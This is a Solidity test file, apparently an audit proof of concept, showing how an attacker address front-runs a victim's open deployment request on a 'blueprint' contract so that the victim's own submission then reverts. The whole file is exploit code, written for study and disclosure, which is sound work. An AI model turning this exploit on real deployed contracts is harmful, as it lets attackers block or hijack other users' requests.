// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L05_r1 is ExhibitHarness {
    function _createOpenRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createOpenRequest(victim, pid1);
        bytes32 req2 = _createOpenRequest(victim, pid2);

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        // Probe before: victim legitimately picks up req1
        bytes memory dataBefore = abi.encodeWithSelector(sel, pid1, req1);
        vm.prank(victim);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate pickup before attack must succeed");

        // Attacker front-runs and picks up req2
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: victim tries to pick up fresh req2, must now revert
        bytes memory dataAfter = abi.encodeWithSelector(sel, pid2, req2);
        vm.prank(victim);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim pickup after attacker front-run must revert");
    }
}
